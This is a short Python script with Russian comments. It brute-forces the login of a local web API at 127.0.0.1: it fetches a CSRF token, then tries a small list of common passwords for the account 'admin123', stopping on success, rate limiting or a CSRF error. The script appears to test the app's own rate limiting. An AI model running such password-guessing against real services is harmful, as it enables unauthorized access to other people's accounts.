
import requests
import time

BASE_URL = "http://127.0.0.1:8001"

CSRF_URL = BASE_URL + "/api/auth/csrf/"
LOGIN_URL = BASE_URL + "/api/auth/login/"

USERNAME = "admin123"

passwords = [
    "123456",
    "qwerty",
    "password",
    "admin",
    "admin123!",
    "admin123",
    "password123"
]

session = requests.Session()

# Получаем CSRF-токен
response = session.get(CSRF_URL)
response.raise_for_status()

csrf_token = session.cookies.get("csrftoken")

if not csrf_token:
    raise RuntimeError("Не удалось получить CSRF-токен")

print(f"Начинаем подбор пароля для {USERNAME}\n")

for number, password in enumerate(passwords, start=1):

    response = session.post(
        LOGIN_URL,
        json={
            "username": USERNAME,
            "password": password
        },
        headers={
            "X-CSRFToken": csrf_token,
            "Referer": LOGIN_URL
        }
    )

    print(f"Попытка {number}: {password} -> {response.status_code}")

    if response.status_code == 200:
        print("\nПароль найден!")
        print(f"Логин: {USERNAME}")
        print(f"Пароль: {password}")
        break

    if response.status_code == 429:
        print("\nСработало ограничение количества запросов!")
        break

    if response.status_code == 403:
        print("\nОшибка CSRF-защиты!")
        break

    time.sleep(1)

else:
    print("\nПароль не найден.")
